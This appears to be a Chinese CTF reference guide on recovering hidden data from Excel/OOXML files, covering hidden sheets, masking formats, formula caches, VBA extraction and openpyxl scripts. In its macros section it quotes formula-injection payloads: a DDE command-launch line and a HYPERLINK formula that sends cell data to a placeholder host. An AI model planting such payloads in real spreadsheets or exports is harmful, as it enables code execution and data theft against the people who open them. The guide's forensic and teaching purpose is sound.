---
title: "CTF Misc - 电子表格隐藏数据与公式分析"
categories: ["misc"]
topics:
  - "xlsx 的 OOXML zip 结构与部件关系"
  - "隐藏行列、veryHidden 工作表与白色字体"
  - "自定义数字格式遮蔽与内联字符串"
  - "宏、外部链接与公式注入"
  - "公式缓存值、计算链与重算"
signals:
  - "文件 magic 为 `50 4b 03 04` 但扩展名是 .xlsx/.xlsm/.docx"
  - "解压后存在 `xl/workbook.xml`、`xl/sharedStrings.xml`、`xl/worksheets/sheet1.xml`"
  - "工作簿内存在 `xl/vbaProject.bin`（OLE 头 `d0 cf 11 e0`）"
  - "`styles.xml` 出现 `<color rgb=\"FFFFFFFF\"/>` 或 `<sz val=\"1\"/>`"
  - "`sheet1.xml` 出现 `hidden=\"1\"`、`width=\"0\"` 或 `state=\"veryHidden\"`"
  - "单元格 `<v>`/`<f>` 非空但界面上显示空白（格式 `;;;` 或白色字体）"
  - "`workbook.xml` 的 `<definedName>` 含 `[1]` 外部引用或 `http` 前缀"
  - "`xl/charts/chart1.xml` 里有 `<c:v>` 缓存值而对应源区域已清空"
load_when: "拿到 .xlsx/.xlsm/.xls 表格、表格型附件，或题目说「打开只能看到空白/提示」时加载，用于解包查隐藏数据并复算公式"
---

# CTF Misc - 电子表格隐藏数据与公式分析

> **适用版本**：Office Open XML（ECMA-376 第 5 版 / ISO 29500）与 Excel 2007–2024、LibreOffice 7.x–25.x；旧 BIFF8（.xls，Excel 97–2003）与 ODF（.ods，OpenDocument 1.2/1.3）
> **最后更新**：2026-12-13
> **覆盖**：OOXML 部件结构、隐藏行列/工作表/字体/数字格式四类遮蔽、inlineStr 与 sharedStrings 差异、公式缓存与重算、vbaProject 与外部链接、openpyxl 提取
> **参考**：ECMA-376、Microsoft Open XML SDK 文档、openpyxl 文档、oletools/olevba、LibreOffice 命令行文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 版本与格式先行

- **ZIP 头**：`xxd -l 4 a.xlsx` 为 `50 4b 03 04` → OOXML（xlsx/xlsm/docx/pptx）；若为 `d0 cf 11 e0 a1 b1 1a e1` → OLE2 复合文档，可能是 .xls 或带宏的 .xls，走 `olevba`/`libreoffice --convert-to`。
- **.ods**：同样是 ZIP，但内部是 `content.xml`、`styles.xml`、`meta.xml`，没有 `xl/` 目录；用 `unzip -l` 看根目录即可区分。
- **Calc 链**：`xl/calcChain.xml` 在 Excel 2010 之后可能被省略；文件里有没有它决定了「改单元格后是否全量重算」的行为差异。
- **扩展名伪装**：文件叫 `flag.xlsx` 但 `file` 报 `Zip archive data` 且内部是 `word/document.xml` → 实际是 docx，别按表格逻辑找。

### 结构层线索

- `unzip -l a.xlsx` 列出部件：只有 `xl/` 前缀是工作簿；出现 `xl/vbaProject.bin` → 含 VBA 宏（.xlsm），宏里常直接写 flag 或解密码。
- 出现 `xl/externalLinks/externalLink1.xml` 与 `xl/externalLinks/_rels/` → 公式引用了外部工作簿或 URL，数据可能根本不在本文件里。
- 出现 `xl/pivotCache/` → 数据透视缓存，缓存里保留源数据的快照，源表删了也能读出来。
- 出现 `xl/drawings/` 与 `xl/media/` → 图表或图片，`media` 下可能有以 DCT/PNG 为 magic 的隐藏图片。
- `xl/comments1.xml` + `xl/drawings/vmlDrawing1.vml` → 单元格批注，批注文本常被忽略但可能写着下一步提示。
- `[Content_Types].xml` 的 `Override` 列表与实际文件对不上 → 有部件被删除或伪造，缺失的 sheet 可能在其它地方被引用。

### 显示层线索

- **全白**：打开表格只看到一片白但网格存在 → 字体色 `rgb="FFFFFFFF"` 或填充色与字体同色；查 `styles.xml` 的 `<font>` 与 `<fill>`。
- **宽度为零**：列被拖到 0 宽或行高设为 0.06 → `sheet1.xml` 里 `width="0" customWidth="1"` 或 `ht="0.06"`。
- **`;;;` 格式**：单元格有值但显示空白，`<numFmt formatCode=";;;"/>` 把正/负/零/文本四个区段全置空，这是最隐蔽的一类。
- **veryHidden**：右键「取消隐藏」也看不到的工作表，`<sheet ... state="veryHidden"/>`；只能改 XML 或用 VBA/宏改 `Visible = -1`。
- **公式正确但值不对**：`<f>` 与 `<v>` 不一致 → 缓存值过期或被人为替换，重算后才是真值。
- **提示语**：表里只有一句「flag 在下一页/下一个 sheet」→ 检查 `definedNames`、超链接、批注、`docProps` 里的作者与标题。

### 按信号选路线

- 纯空白表 → 先 `unzip -o` 解包，`grep -r 'flag\|ctf'` 全部件扫一遍（最快命中）。
- 有 `vbaProject.bin` → `olevba --decode` 导出宏源码，看 `Shell`/`CreateObject`/`Chr(` 拼接；宏密码用 `msoffcrypto-tool` 或 olevba 的 bypass 选项。
- 有外部链接 → 读 `externalLink1.xml` 的 `sheetName` 与 rels 里的 `Target`，可能是本地路径或 http URL。
- 有图表 → 读 `xl/charts/*.xml` 的 `<c:v>` 缓存系列，图表引用的数据源常已被删除。
- 值算不出来 → 用 LibreOffice 打开重算并导出 CSV，或自己按公式逐格实现。
- 单元格是 `inlineStr` → `sharedStrings.xml` 里找不到，必须查 `sheetN.xml` 的 `<is><t>`。

### 补测清单（按序执行，命中即止）

1. `file` + `xxd -l 8`：确认 ZIP 还是 OLE2，决定用 unzip 还是 oletools。
2. `unzip -l`：列出全部部件，标记可疑路径（vbaProject、externalLinks、pivotCache、media）。
3. `grep -rn 'flag\|ctf\|key' xl/`：在解包目录里全量搜字符串。
4. `grep -c 'hidden="1"' xl/worksheets/*.xml` 与 `grep -o 'state="[a-zA-Z]*"' xl/workbook.xml`：量化隐藏范围。
5. `libreoffice --headless --convert-to csv`：把每个 sheet 转 CSV，看是否有一列「看起来空」。
6. `python3 -c "import openpyxl;..."` 列出所有 sheet 的 `sheet_state` 与 `max_row/max_column`。

## 核心知识点

### OOXML 的打包结构与部件关系

- 一个 xlsx 最小集：`[Content_Types].xml`、`_rels/.rels`、`xl/workbook.xml`、`xl/_rels/workbook.xml.rels`、`xl/worksheets/sheet1.xml`；字符串、样式、主题按需附加。
- `[Content_Types].xml` 用 `Default Extension="xml" ContentType="..."` 与 `Override PartName="/xl/workbook.xml"` 声明类型，Excel 靠它决定怎么解析；篡改它可以让部件「隐身」。
- `xl/workbook.xml` 的 `<sheets>` 给出 `name`、`sheetId`、`r:id`，`r:id` 通过 `xl/_rels/workbook.xml.rels` 映射到具体 sheet 文件；改映射即可让某张表指向另一份 XML。
- `xl/sharedStrings.xml` 是去重后的字符串池，`<si><t>文本</t></si>`；单元格用 `<c r="A1" t="s"><v>3</v></c>` 指第 3 个 `<si>`，索引从 0 开始。
- `inlineStr` 是另一种写法：`<c r="A1" t="inlineStr"><is><t>文本</t></is></c>`，字符串不进 sharedStrings —— 只 grep sharedStrings 会漏。
- 富文本 `<si><r><t>分</t></r><r><t>段</t></r></si>` 会把一个单元格拆成多个 `<r>`，`strings` 看不出完整词，必须拼接所有 `<t>`。
- 拼音字段 `<rPh>` 里的文本是给东亚注音用的，不属于显示内容，但常被塞入额外数据。
- 转义规则：XML 里 `&` 写作 `&amp;`，`<` 写作 `&lt;`；Excel 另有 `_x000D_`（CR）、`_x005F_`（下划线转义）这类私有编码，读原始文本时要还原。
- 布尔与错误：单元格类型 `t="b"` 的值是 0/1，`t="e"` 是 `#DIV/0!` 这类错误串，`t="str"` 是公式返回的字符串。
- `docProps/core.xml` 记录 `dc:creator`、`cp:lastModifiedBy`、`dcterms:created`；`docProps/app.xml` 记录 `Application`、`Company`，是元数据题的常客。

```bash
# 1) 判断类型并完整解包
xxd -l 8 a.xlsx
mkdir -p x && unzip -o a.xlsx -d x
# 2) 全量搜关键字（含 XML 实体形态）
grep -rn --include='*.xml' -E 'flag|ctf|key|pass' x/
# 3) 看有哪些部件
find x -type f | sed 's|^x/||' | sort
```

### 隐藏行列、不可见工作表与单元格伪装

- 列隐藏：`<cols><col min="3" max="3" width="0" hidden="1" customWidth="1"/></cols>`；`width="0"` 与 `hidden="1"` 可单独出现，只查 `hidden` 会漏掉宽度为 0 的。
- 行隐藏：`<row r="7" hidden="1" ht="0.06" customHeight="1">`；行高小于 1 磅时内容仍在，只是视觉上一根线。
- 工作表状态：`<sheet name="h" sheetId="2" state="hidden"/>` 与 `state="veryHidden"`；veryHidden 在 Excel UI 里不可取消隐藏，只有 VBA 的 `xlSheetVisible = -1` 或改 XML 才行。
- 分组折叠：`<row ... outlineLevel="1" collapsed="1">` 只是折叠，不属于隐藏，展开就在，别误判。
- 白色字体：`styles.xml` 的 `<font><sz val="11"/><color rgb="FFFFFFFF"/><name val="宋体"/></font>`，配合 `<cellXfs>` 的 `applyFont="1"` 生效；判据是同一 `<xf>` 的 `fontId` 指向白色字体。
- 同色填充 + 同色字体更彻底：`<fill><patternFill patternType="solid"><fgColor rgb="FFFFFFFF"/>`，白底白字，选中单元格才看得到。
- 字号 1：`<sz val="1"/>` 让字缩到几乎不可见，`openpyxl` 读出来仍是完整字符串，导出 CSV 就露出来。
- 自定义缩放：`sheetView zoomScale="10"`，界面缩到 10%，看起来一片空白，实际数据都在。
- 打印区域与分页符：`<printOptions>`、`<pageSetup>`、`<rowBreaks>` 可以把内容挤到「打印才看得见」的位置，本质仍是普通单元格。
- 隐藏的 `definedName`：`<definedName name="_xlnm._FilterDatabase" localSheetId="0" hidden="1">` 记录筛选范围，有时被拿来存坐标或密码。
- 数据验证列表：`<dataValidation type="list" sqref="A1"><formula1>"是,否,flag"</formula1>`，提示串里可能写答案。
- 超链接：`<hyperlink ref="A1" r:id="rId3"/>` 配合 rels 的 `TargetMode="External"`，指向本地文件或 URL，常是「下一步在哪」。

### 样式与数字格式遮蔽

- `<numFmt numFmtId="164" formatCode=";;;"/>` 四段（正;负;零;文本）全空 → 单元格有值但界面完全空白，这是最常用的「无痕隐藏」。
- 自定义格式还能做到「只显示某一部分」：`formatCode="0;-0;;@"` 让零值不显示、文本照常显示，看起来像随机空格。
- 格式还可以塞字面量：`formatCode="\"flag{\"0\"}\""` 把内容包装成 `flag{...}` 的外观，本质仍是单元格值。
- `cellStyleXfs` 与 `cellXfs` 两级：`<xf>` 的 `numFmtId` 决定显示格式，`fontId`/`fillId` 决定外观；只看 `styles.xml` 定义不看 `<c s="k">` 的 `s` 索引会错配。
- 条件格式 `<conditionalFormatting>` 可让「满足某条件的单元格变白」，条件本身写在 `<formula>` 里，常含提示或校验逻辑。
- 合并单元格 `<mergeCell ref="A1:D4"/>`：只有左上角有值，其余为空；但被合并区域的其他单元格在 XML 里可能仍带旧值。
- 列宽 0 与「隐藏」在视觉上等价，但 `openpyxl` 里 `column_dimensions['C'].hidden` 与 `.width` 是两个属性，必须都查。
- 主题色：`<color theme="0"/>` 依赖 `xl/theme/theme1.xml`，判断「白字」时要解析主题映射，不能只看 `rgb`。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 界面空白但有网格 | `<v>` 非空且 `numFmtId` 指向 `;;;` | 导出 CSV 或读 `<v>` 原值 |
| 看不到某张表 | `workbook.xml` 里 `state="veryHidden"` | 改 XML 为 `visible` 或 openpyxl 改 `sheet_state` |
| 单元格被截断 | 列宽 0 / 行高 0.06 | 批量设置 width/height 后重新看 |
| 白底白字 | `font/color` 与 `fill/fgColor` 均为 FFFFFF | 改字体色或直接读值 |
| 值在但算不对 | `<f>` 与 `<v>` 不符 | 强制重算并对比 |
| 字符串搜不到 | `t="inlineStr"` 未进 sharedStrings | 搜 `<is><t>` |

```bash
# 把所有 sheet 转成 CSV（LibreOffice 会按当前缓存值导出）
soffice --headless --convert-to csv --outdir out a.xlsx
# 只看隐藏信息（无需 Excel）
unzip -p a.xlsx xl/workbook.xml | tr '>' '>\n' | grep -E 'sheet |definedName'
unzip -p a.xlsx xl/worksheets/sheet1.xml | grep -oE '<c [^>]*>' | grep -E 'hidden|s="[0-9]+"'
```

### 公式、计算链与缓存值

- 单元格结构：`<c r="B2"><f>SUM(A1:A3)</f><v>6</v></c>`，`<f>` 是公式文本，`<v>` 是上次计算缓存；打开时不一定重算，所以两者可能矛盾。
- 共享公式：`<f t="shared" ref="B2:B9" si="0">A2*2</f>`，只有第一个带表达式，其余是 `<f t="shared" si="0"/>`；解析时必须按 `si` 回填。
- 数组公式：`<f t="array" ref="C2:C9">{...}</f>`，Excel 365 的动态数组还可能是 `<f t="array">` + 溢出区域 `#SPILL!`。
- `_xlfn.` 前缀：`_xlfn.CONCAT`、`_xlfn.XLOOKUP` 表示「比当前文件格式版本新的函数」，LibreOffice 与老 Excel 可能直接报 `#NAME?`。
- `calcChain.xml` 记录计算依赖顺序（`<c r="A1" i="1"/>`），Excel 2010 起写入时可能省略；缺它时 Excel 会全量重算，反而更准。
- 重算开关：LibreOffice 对 xlsx 默认「从不重算」，`--convert-to csv` 拿到的是缓存值；要真算得用 Basic 宏调 `calculateAll()` 或改 `RecalcOptimalRowHeightMode` 相关设置。
- 循环引用：`<calcPr iterate="1" iterateCount="100"/>` 在 `workbook.xml` 里，题目可能靠迭代求固定点，手算要模拟迭代次数。
- 公式里的隐藏信息：`=MID("ZmxhZ3s=",1,4)`、`=CHAR(102)&CHAR(108)`、`=CONCAT(A1:A9)` 都能把明文拆碎，`grep` 原始 XML 时字符串是完整的，只有常量池被拆。
- 计算属性：`<calcPr calcMode="manual" fullCalcOnLoad="1"/>`，手动模式 + 加载时全算，是「打开才出结果」的典型配置。
- 跨表引用：`Sheet2!A1` 与 `'带 空格'!A1`（带引号）两种写法，解析时要处理引号与 `!`。

```python
# 用 openpyxl 同时读「公式」与「缓存值」，两者对比即可发现被改过的单元格
import openpyxl
wf = openpyxl.load_workbook('a.xlsx', data_only=False)   # 读公式
wv = openpyxl.load_workbook('a.xlsx', data_only=True)    # 读缓存值
for name in wf.sheetnames:
    sf, sv = wf[name], wv[name]
    print('==', name, 'state=', sf.sheet_state, 'dims=', sf.dimensions)
    for row in sf.iter_rows():
        for c in row:
            if isinstance(c.value, str) and c.value.startswith('='):
                v = sv[c.coordinate].value
                print(c.coordinate, c.value, '->', v)
```

### 宏、外部链接与危险函数

- `xl/vbaProject.bin` 是 OLE 复合文档，magic `d0 cf 11 e0 a1 b1 1a e1`；里面是压缩后的 VBA 源码（`VBA/Module1`、`PROJECT` 流），`olevba` 能直接列宏并反混淆。
- 宏密码不是加密而是「工程锁定」，`olevba --decode` 或 `msoffcrypto-tool` 常能直接拿到源码；真加密的 vbaProject 用 `EvilClippy`/`OfficePurge` 也能剥。
- 宏里的典型 flag 写法：`Chr(102) & Chr(108) & ...`、`StrReverse`、`Base64` 自定义表、`Environ("USERNAME")` 参与密钥。
- `Auto_Open` / `Workbook_Open` / `Document_Open` 是自动执行入口，`olevba` 输出里优先看这几个子过程。
- 外部链接：`xl/externalLinks/externalLink1.xml` 的 `<externalBook r:id="rId1">`，`_rels` 里 `Target="file:///C:\path\other.xlsx"` 或 `http://...`；`TargetMode="External"` 是判据。
- 公式注入（CSV Injection）：单元格以 `=`、`+`、`-`、`@`、制表符、回车开头时，Excel/WPS 会当公式执行；经典载荷 `=cmd|' /C calc'!A0`（DDE）、`=HYPERLINK("http://x/?d="&A1)`（外带）、`=WEBSERVICE(...)`（新版本已限制）。
- DDE 在新版 Office 默认弹安全警告并被禁用，但 CTF 里常只需「构造出会被执行的单元格」而非真执行。
- `=IMPORTXML`/`=IMPORTHTML`/`=IMPORTDATA` 在 Google Sheets 里可外带数据，Excel 对应的是 Power Query，判据是公式前缀。
- 宏之外还有 XLL/COM 加载项引用（`xl/` 里没有，但 `[Content_Types].xml` 有 `application/vnd.ms-excel.addin`），CTF 少见，看到即换方向。

### 用 openpyxl 与命令行取数

- `openpyxl.load_workbook(path)` 默认 `data_only=False`，给出公式文本；`data_only=True` 给缓存值，若文件从未被 Excel 打开过，缓存值可能是 `None`。
- `read_only=True` 用流式解析，适合超大表；代价是不能随机访问、不能改。
- `wb.sheetnames` 与 `ws.sheet_state` 能列出 `visible`/`hidden`/`veryHidden`，这是绕过 UI 限制的最快方式。
- `ws.max_row` / `ws.max_column` 在 `read_only` 下可能不准（依赖 dimension 记录），必要时 `ws.calculate_dimension(force=True)`。
- `ws.column_dimensions['C'].hidden` 与 `ws.row_dimensions[7].hidden` 分别对应列/行隐藏；宽度用 `.width`。
- 单元格字体：`cell.font.color.rgb`（返回 `FFFFFFFF` 这类 ARGB），填充用 `cell.fill.fgColor.rgb`。
- 数字格式：`cell.number_format` 直接给 `;;;` 或 `0.00`；用它判断「被格式遮蔽」比读 styles.xml 快。
- 批注：`cell.comment.text`；openpyxl 3.x 里批注对象是 `openpyxl.comments.Comment`。
- 合并区域：`ws.merged_cells.ranges` 列出 `A1:D4`，被合并者的值只保留左上角。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范层（ECMA-376 的 OOXML 部件模型、BIFF8、ODF 1.3 的可见性属性）｜L2 实现层（openpyxl、olevba 与 msoffcrypto-tool、LibreOffice 的重算开关）｜L3 环境层（Excel 365 与 WPS 对 `_xlfn.` 与公式注入的支持、`calcChain.xml` 是否被写出）｜L4 题型层（给纯空白表找隐藏数据 vs 给表格复算公式）；规范层稳，L2/L3 的差异才是"同一份表算出两个答案"的原因。
- **L1｜OOXML 部件模型与两套字符串池**：仍然成立。`[Content_Types].xml` 加 `_rels` 的部件寻址、`<c t="s"><v>idx</v></c>` 指向 `sharedStrings.xml` 第 idx 个 `<si>`、以及 `t="inlineStr"` 的 `<is><t>` 不进字符串池，这些从 ECMA-376 第 5 版起未变；只 grep sharedStrings 一定会漏 inlineStr 与 `<r><t>` 拆开的富文本。
- **L1｜三类显示层遮蔽的判据**：仍然成立。`formatCode=";;;"` 四段全空、`<color rgb="FFFFFFFF"/>` 白字、`state="veryHidden"` 三种遮蔽都只是显示层属性，单元格值仍在 `<v>` 里；判据是"`cell.value` 非空但导出 CSV 为空"，与 Excel 版本无关。
- **L1｜公式 `<f>` 与缓存 `<v>` 的关系**：条件可用。`<f>` 是公式文本、`<v>` 是上次计算的缓存，二者可以矛盾；`calcChain.xml` 在 Excel 2010 之后可能被省略、缺它时反而会全量重算，所以"有缓存值"不等于"值是对的"，重算才是唯一可信路径。
- **L2｜openpyxl 3.1.5（2024-06）的接口行为**：仍然成立。`data_only=False/True` 两态、`sheet_state` 返回 visible/hidden/veryHidden、`cell.number_format` 直接给 `;;;`，这几个接口在 3.1.x 内稳定；注意 `data_only=True` 在"文件从未被 Excel 打开过"时给 `None`，不是 0 也不是空串。
- **L2｜`_xlfn.` 新函数与重算开关**：窗口收窄。`_xlfn.CONCAT`、`XLOOKUP`、`TEXTJOIN` 这类"比文件格式新的函数"在老 Excel 与部分 LibreOffice 上直接 `#NAME?`，而 LibreOffice 对 xlsx 默认"从不重算"、`--convert-to csv` 拿到的是缓存值；要真算得改 `OOXMLRecalcMode` 或用 Basic 宏调 `calculateAll()`，否则会把 `#NAME?` 当答案。
- **L2｜VBA 与 `vbaProject.bin`**：条件可用。`vbaProject.bin` 是 OLE 复合文档（`d0 cf 11 e0` 头），`olevba --decode` 仍能列出模块并反混淆；宏密码多数只是"工程锁定"而非真加密，2023 年后新版 Office 对宏的默认封禁只影响执行、不影响静态提取。
- **L3｜公式注入的实际触发条件**：窗口收窄。CSV 里以 `=`、`+`、`-`、`@` 开头的单元格会被当公式，但 `=cmd|`（DDE）在新版 Office 默认被拦并弹安全提示，`=WEBSERVICE` 与 `=HYPERLINK` 的外带能力也随版本收窄；CTF 里通常只需"构造出会被解析成公式的单元格"，不必真求外带成功。
- **L3｜LibreOffice 与 Excel 的结果差异**：仍然成立。浮点求和、1900/1904 日期基准、`_xlfn.` 函数支持度三处差异会让同一张表在两套工具里算出不同值；结论里必须写明用了哪个工具与哪个版本，否则 flag 形态对但值不对时无法归因。
- **L4｜题型从"白字加隐藏表"迁到组合遮蔽**：仍然成立。早期多为单一手法，2023 年后更多是 `;;;` 格式遮蔽加公式拆常量加图表缓存 `<c:v>` 的组合，需要同时读字节层（XML）与显示层（CSV 导出）；只解包 grep 一遍就能过的题已经很少。
- **验证**：`unzip -t a.xlsx` 无 CRC 错误后，用 `python -c "import openpyxl; wb=openpyxl.load_workbook('a.xlsx'); print([(w.title,w.sheet_state) for w in wb.worksheets])"` 列出全部表与状态，`sheet_state` 为 visible 的表数必须等于 `workbook.xml` 里 `<sheet>` 的数量；再把 `number_format == ';;;'` 的单元格值与 `soffice --headless --convert-to csv` 的结果比对，两者不一致才说明确实被格式遮蔽。

## 攻击链与解题流程

### Step 1 定型与解包

**目的**：确定容器类型（ZIP/OLE2/ODF），拿到可 grep 的部件树。
**命令**：

```bash
file a.xlsx; xxd -l 8 a.xlsx
mkdir -p x && unzip -o a.xlsx -d x
find x -type f | sed 's|^x/||' | sort
```

**失败分支**：`file` 报 `Composite Document File V2` → 是 .xls，改用 `olevba a.xls`、`libreoffice --headless --convert-to xlsx` 转格式后重来；若 `unzip` 报 `extra field` 或 CRC 错误 → 用 `7z x` 或 `bsdtar -xf` 容错解包；若是 .ods → `unzip` 后看 `content.xml`，用 `odfpy` 或 `libreoffice --convert-to xlsx`。

### Step 2 全量字符串与结构扫描

**目的**：用最低成本先撞出明文 flag 或「下一步提示」，再决定是否深入逆向公式。
**命令**：

```bash
grep -rn --include='*.xml' -E 'flag|ctf|\{.{4,}\}' x/ | head -20
grep -o 'state="[a-zA-Z]*"' x/xl/workbook.xml | sort | uniq -c
grep -c 'hidden="1"' x/xl/worksheets/*.xml
grep -l 'vbaProject' x/\[Content_Types\].xml
```

**失败分支**：`grep` 无命中 → 说明字符串被拆进公式或编码过，转 Step 3；若 gzip 压缩的部件（`[Content_Types].xml` 之外的 `.xml` 一般不压缩，但 `.bin` 会）搜不到 → 先 `unzip -p` 解到临时目录再搜；若中文乱码 → 确认文件是 UTF-8，转 `iconv -f gb18030`（.xls 转出来的 CSV 常是 GBK）。

### Step 3 解除显示层遮蔽

**目的**：把隐藏行列、veryHidden 表、白字、`;;;` 全部还原成可见可导出状态。
**命令**：

```bash
python3 - <<'PY'
import openpyxl
wb = openpyxl.load_workbook('a.xlsx')
for ws in wb.worksheets:
    print(ws.title, ws.sheet_state, ws.dimensions, ws.max_row, ws.max_column)
    ws.sheet_state = 'visible'
    for col in ws.column_dimensions.values():
        if col.hidden or (col.width or 10) < 3:
            col.hidden = False; col.width = 20
    for row in ws.row_dimensions.values():
        if row.hidden or (row.height or 15) < 6:
            row.hidden = False; row.height = 15
wb.save('visible.xlsx')
PY
soffice --headless --convert-to csv --outdir out visible.xlsx
```

**失败分支**：`openpyxl` 保存时报 `KeyError`/丢样式 → 改用直接改 XML（`sed 's/state="veryHidden"/state="visible"/'`）再重新打包；若表有密码保护（`<sheetProtection>`）→ 删掉该节点即可，保护只是 UI 层；若单元格是 `;;;` 且 openpyxl 读不到值 → 说明值是 `<v>` 里的数字，按 `number_format` 判断后直接取 `cell.value`。

### Step 4 复算公式与还原逻辑

**目的**：在「缓存值不可信」的前提下拿到真实计算结果，并还原出题人写的校验逻辑。
**命令**：

```bash
# 强制重算：用 Basic 宏打开-计算-另存
soffice --headless --norestore "macro:///Standard.Module1.Recalc" a.xlsx 2>/dev/null || true
# 备用：逐个公式手工实现
python3 -c "
import openpyxl;wb=openpyxl.load_workbook('a.xlsx')
ws=wb.active
print([ (c.coordinate,c.value) for r in ws.iter_rows() for c in r if isinstance(c.value,str) and c.value.startswith('=')][:20])"
```

**失败分支**：宏方式不可用 → 用 `libreoffice --headless --convert-to xlsx --infilter="Calc MS Excel 2007 XML"` 再读，或在 `Tools > Options > Calc > Formula > Recalculation on File Load` 设为「Always recalculate」（配置项 `org.openoffice.Office.Calc/Formula/Load/OOXMLRecalcMode` 值 0）后重试；若公式引用外部工作簿 → 先补一个同名空文件骗过引用，再让重算报 `#REF!` 从而暴露引用路径；若公式是 `_xlfn.` 新函数 → 换最新版 LibreOffice 或手工按语义实现。

### Step 5 交叉验证与提交

**目的**：确认 flag 不是诱饵、不是缓存脏值、不是被格式包装出来的假象。
**命令**：

```bash
md5sum a.xlsx visible.xlsx
grep -rn 'flag{' x/ | wc -l
python3 -c "
import zipfile;z=zipfile.ZipFile('a.xlsx');print([i.filename for i in z.infolist() if i.file_size>100000])"
```

**失败分支**：多处 flag 不一致 → 按「谁引用了谁」排优先级，公式计算出的优先于注释里的；若 flag 形态对但校验不过 → 检查是否含零宽字符或大小写被格式改过（`=UPPER()`）；若重算后与缓存差异巨大 → 以重算为准，并在报告里注明版本（Excel 与 LibreOffice 对浮点与日期序列号的处理不同）。

## 常见变体与绕过

- **白色字体**：`<color rgb="FFFFFFFF"/>` 白底白字；判据是字体色与填充色同为 `FFFFFFFF`，选中后可见。
- **宽度为零的列**：`width="0" customWidth="1"`；判据是 `openpyxl` 里该列 `width == 0` 而单元格有值。
- **veryHidden 工作表**：`state="veryHidden"`；判据是 UI 右键无「取消隐藏」、`sheet_state` 返回 `veryHidden`。
- **`;;;` 数字格式**：四段全空；判据是 `cell.number_format == ';;;'` 且 `cell.value` 非空。
- **inlineStr 藏串**：字符串不进 sharedStrings；判据是 `sharedStrings.xml` 里搜不到但 `sheet1.xml` 有 `<is><t>`。
- **富文本拆字**：`<si><r><t>fl</t></r><r><t>ag</t></r></si>`；判据是 `strings` 只看到碎片，拼接后才有意义。
- **公式拆常量**：`=CHAR(102)&CHAR(108)`；判据是 `<f>` 里大量 `CHAR`/`CODE`/`MID`，`<v>` 是结果。
- **图表缓存**：源数据已删，`chart1.xml` 里 `<c:v>` 仍留旧值；判据是 `<c:ref>` 指向空区域但缓存有数。
- **数据透视缓存**：`pivotCacheDefinition1.xml` 内嵌 `<sharedItems>`，含源数据的离散值快照。
- **宏内藏 flag**：`vbaProject.bin` 里 `Chr()` 拼接；判据是 `olevba` 输出出现 `Auto_Open`/`Workbook_Open`。
- **外部链接外带**：`externalLink` 指向 `http://` 或 `file:///`；判据是 rels 里 `TargetMode="External"`。
- **ZIP 注释/extra field 藏数据**：xlsx 是 ZIP，`zip -z` 的注释与 extra field 不显示在 `unzip -l` 里；判据是 `zipdetails` 或 `unzip -z` 有异常文本。
- **CSV 注入**：单元格以 `=`/`+`/`-`/`@` 开头；判据是导出 CSV 后用 `head -c1` 看首字符集合。

## 工具与脚本模板

- `unzip -o a.xlsx -d x` / `7z x a.xlsx -ox`：解包，7z 对损坏 CRC 更宽容。
- `zipdetails a.xlsx`：逐条列 ZIP 记录（含 comment 与 extra field），查隐藏载荷。
- `olevba a.xlsm`：导出 VBA 宏源码与可疑关键字，`--decode` 解混淆。
- `msoffcrypto-tool`：处理加密的 Office 文件，`-p` 提供密码、`--decrypt` 输出明文容器。
- `libreoffice --headless --convert-to csv`：批量转 CSV，`--outdir` 指定输出目录。
- `openpyxl`：读写 xlsx 的首选库，`data_only` 切公式/值两态。
- `pandas.read_excel(engine='openpyxl')`：快速看表，但对合并单元格与多表头不友好。
- `xlrd`（仅支持 .xls，1.2 之后不再支持 xlsx）：读老 BIFF8 文件。
- `xlsx2csv`：命令行转 CSV，比 LibreOffice 轻，但对公式只给缓存值。
- `binwalk -e`：扫内层容器（`embeddings/` 里常藏 zip/png）。
- `exiftool a.xlsx`：读 docProps 与 ZIP 级元数据，快速看作者/软件/时间。
- `strings -el`：扫 UTF-16LE 串，.xls 与某些内嵌对象是 UTF-16。
- `grep -aoP '[\x20-\x7e]{6,}'`：从二进制部件里捞可打印串。

```python
#!/usr/bin/env python3
# xlsweep.py —— 解包 + 全表遍历：打印隐藏状态、被格式遮蔽的单元格、公式与值差异
# 依赖：openpyxl（pip install openpyxl）；对 .xls 需先转成 .xlsx
import sys, zipfile, re
import openpyxl

path = sys.argv[1]

# 1) ZIP 层：列部件 + 找可疑路径与 ZIP 注释
with zipfile.ZipFile(path) as z:
    names = z.namelist()
    for n in names:
        if re.search(r'(vbaProject|externalLink|pivotCache|embeddings|media)', n):
            print('[part]', n, z.getinfo(n).file_size)
    if z.comment:
        print('[zip-comment]', z.comment[:200])

# 2) 工作簿层：隐藏表 / 隐藏行列 / 被格式遮蔽的单元格
wb = openpyxl.load_workbook(path, data_only=False)
for ws in wb.worksheets:
    if ws.sheet_state != 'visible':
        print('[sheet]', ws.title, ws.sheet_state, ws.dimensions)
    hidden_cols = [k for k, v in ws.column_dimensions.items() if v.hidden or (v.width or 9) < 3]
    hidden_rows = [k for k, v in ws.row_dimensions.items() if v.hidden or (v.height or 15) < 6]
    if hidden_cols or hidden_rows:
        print('[hidden]', ws.title, 'cols=', hidden_cols[:8], 'rows=', hidden_rows[:8])
    for row in ws.iter_rows():
        for c in row:
            if c.value is None:
                continue
            fmt = c.number_format or ''
            color = getattr(getattr(c.font, 'color', None), 'rgb', None)
            if fmt.strip(';') == '' or (isinstance(color, str) and color.upper().endswith('FFFFFF')):
                print('[masked]', ws.title, c.coordinate, repr(c.value)[:80], 'fmt=', fmt, 'color=', color)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `openpyxl` 打开就报 `BadZipFile` | 文件其实是 .xls（OLE2）或已损坏 ZIP | 先 `file`/`xxd` 判型，.xls 用 `xlrd`/LibreOffice 转 |
| `data_only=True` 读出来全是 `None` | 文件从未被 Excel 打开，没有缓存值 | 改用 LibreOffice 打开重算并另存，再读缓存 |
| 解包后 XML 全是压缩后的二进制 | 部件用了 ZIP deflate 且被当成文本看 | 用 `unzip` 正常解，别用文本编辑器直接看 .xlsx |
| grep 不到 flag 但界面有内容 | 字符串在 `inlineStr` 或富文本 `<r><t>` 里被拆开 | 搜 `<is>` 与所有 `<t>`，拼接后再匹配 |
